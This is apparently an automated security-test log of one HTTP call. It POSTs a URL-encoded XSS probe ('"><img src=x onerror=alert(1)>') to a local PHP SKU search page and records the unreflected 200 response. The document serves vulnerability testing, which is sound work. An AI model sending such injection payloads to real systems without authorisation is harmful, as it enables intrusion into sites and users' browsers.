# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-5
- **Identifier**: test_sku_search_xss_img_tag_ra
- **Call ID**: 3Eyc1YG5Sed5PJa1urCizZEGH8B

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: search=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (306 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

search=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
[info] remote 127.0.0.1:8081 is open
[info] dns: 268ns, connect: 453.64µs, server: 29.559483ms, total: 30.794302ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:306] saved to /home/djx/yakit-projects/temp/http-request-1772786144.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-924188943.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:00:34 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
